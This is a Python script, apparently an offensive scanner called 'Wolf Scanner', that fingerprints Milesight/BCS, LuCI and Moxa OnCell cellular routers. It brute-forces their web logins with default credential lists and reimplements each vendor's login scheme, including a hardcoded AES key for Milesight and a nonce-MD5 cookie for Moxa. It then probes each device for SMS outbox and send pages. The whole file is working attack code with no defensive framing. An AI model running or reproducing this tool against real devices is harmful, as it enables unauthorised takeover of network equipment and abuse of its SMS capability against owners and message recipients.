#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Wolf Scanner — BCS/Milesight + LuCI + Moxa detection/login/SMS"""
import base64, hashlib, json, re, time
from urllib.parse import urlparse
import requests

try:
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import pad
    HAS_CRYPTO = True
except ImportError:
    HAS_CRYPTO = False

AES_KEY = b"1111111111111111"
AES_IV  = b"2222222222222222"

CRED_LISTS = {
    "milesight": [("admin", "password")],
    "moxa": [("admin", "moxa"), ("admin", ""), ("admin", "admin")],
    "luci": [("admin", "admin"), ("admin", ""), ("admin", "password"), ("root", ""), ("root", "admin"), ("root", "password"), ("root", "root")],
}

def _session():
    s = requests.Session()
    s.verify = False
    s.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"})
    return s

# ===== BCS / Milesight =====
BCS_MODELS = {"UR32","UR32L","UR35","UR41","UR75","UR75S","UF51","UR32X","BCS","BCS-R4GDS"}
BCS_OEMS = {"4801","0000","0001","4800","4802"}
BCS_PN = ("L04","L05","L07","L08","MS","UR")

def detect_bcs(base, timeout=4):
    try:
        s = _session()
        r = s.post(f"{base}/islogin", timeout=timeout)
        if r.status_code != 200: return None
        try: data = r.json()
        except Exception: return None
        if not isinstance(data, dict): return None
        model = str(data.get("model","")).upper()
        oem = str(data.get("oem",""))
        rtver = str(data.get("rtver",""))
        pn = str(data.get("pn","")).upper()
        if any(m in model for m in BCS_MODELS): return data
        if oem in BCS_OEMS: return data
        if any(pn.startswith(p) for p in BCS_PN): return data
        if "4801" in rtver or "32.3." in rtver or "35." in rtver: return data
    except Exception: pass
    return None

def login_bcs(base, user, pwd, timeout=4):
    if not HAS_CRYPTO: return None
    try:
        cipher = AES.new(AES_KEY, AES.MODE_CBC, AES_IV)
        enc = base64.b64encode(cipher.encrypt(pad(pwd.encode(), 16))).decode()
    except Exception: return None
    payload = {"id":"1","execute":1,"core":"user","function":"login","values":[{"username":user,"password":enc}]}
    try:
        s = _session()
        r = s.post(f"{base}/cgi", data=json.dumps(payload), timeout=timeout)
        if r.status_code != 200: return None
        data = r.json()
        if data.get("status") in (0, "0"):
            msg = (str(data.get("message","")) + str(data.get("msg",""))).lower()
            if not any(w in msg for w in ("error","fail","denied","invalid")):
                return s
    except Exception: pass
    return None

def sms_bcs(base, timeout=4):
    try:
        s = _session()
        payload = {"id":99,"execute":1,"core":"yruo_sms","function":"query_outbox","values":[{"base":"query_outbox","limit":1,"start":0}]}
        r = s.post(f"{base}/cgi", data=json.dumps(payload), timeout=timeout)
        if r.status_code == 200:
            body = r.text.lower()
            if any(w in body for w in ("yruo_sms","sms_","outbox","inbox")):
                return "yruo_sms"
    except Exception: pass
    return None

# ===== LuCI =====
def detect_luci(base, timeout=4):
    try:
        s = _session()
        r = s.get(f"{base}/cgi-bin/luci", timeout=timeout, allow_redirects=True)
        if r.status_code not in (200, 302, 401, 403): return False
        text = (r.text or "").lower()
        if "luci_username" in text and "luci-static/bootstrap" in text: return True
        if "cellular status" in text or ("cellular" in text and "strength" in text): return True
        if "cell_router" in text or "cm685" in text: return True
        for c in s.cookies:
            if "sysauth" in c.name.lower(): return True
    except Exception: pass
    return False

def login_luci(base, user, pwd, timeout=4):
    try:
        s = _session()
        r = s.post(f"{base}/cgi-bin/luci", data={"luci_username":user,"luci_password":pwd}, timeout=timeout, allow_redirects=False)
        for c in s.cookies:
            if "sysauth" in c.name.lower(): return s
        if r.status_code == 302 and "/admin" in (r.headers.get("Location","") or ""): return s
    except Exception: pass
    return None

def sms_luci(base, timeout=4):
    s = _session()
    for path in ["/cgi-bin/luci/admin/services/sms","/cgi-bin/luci/admin/modem/sms","/cgi-bin/luci/admin/services/sms-tool"]:
        try:
            r = s.get(base + path, timeout=timeout)
            if r.status_code in (200, 401, 403):
                if any(w in (r.text or "").lower() for w in ("sms","message","send")):
                    return path
        except Exception: pass
    return None

# ===== Moxa =====
MOXA_STRINGS = ["moxa oncell","oncell 3120","oncell g3150","oncell g3110","3120-lte"]

def detect_moxa(base, timeout=4):
    try:
        s = _session()
        r = s.get(f"{base}/Login.asp", timeout=timeout, allow_redirects=True)
        if r.status_code != 200: return False
        text = (r.text or "").lower()
        if any(sig in text for sig in MOXA_STRINGS): return True
        if 'name="username"' in text and 'name="password"' in text and "oncell" in text: return True
    except Exception: pass
    return False

def login_moxa(base, user, pwd, timeout=4):
    try:
        s = _session()
        s.get(f"{base}/Login.asp", timeout=timeout)
        ms = int(time.time() * 1000)
        r = s.get(f"{base}/webNonce", params={"user":user,"time":ms}, timeout=timeout)
        nonce = (r.text or "").strip()
        if not re.fullmatch(r"[0-9a-fA-F]{32}", nonce): return None
        sid = hashlib.md5((pwd + nonce).encode("latin-1")).hexdigest()
        host = urlparse(base).hostname
        if host: s.cookies.set("ssionID1", sid, path="/", domain=host)
        body = {"Username":user,"Password":"","iw_interface":"web","Submit.x":"42","Submit.y":"15"}
        r = s.post(f"{base}/home.asp", data=body, headers={"Referer":f"{base}/Login.asp","Origin":base}, timeout=timeout, allow_redirects=True)
        text = r.text or ""
        if "toplogo" in text and "InputPassword" not in text: return s
    except Exception: pass
    return None

def sms_moxa(base, session, timeout=4):
    try:
        r = session.get(f"{base}/manualSMS.asp", timeout=timeout)
        if r.status_code == 200 and "InputPassword" not in (r.text or ""):
            return "/manualSMS.asp"
    except Exception: pass
    return None
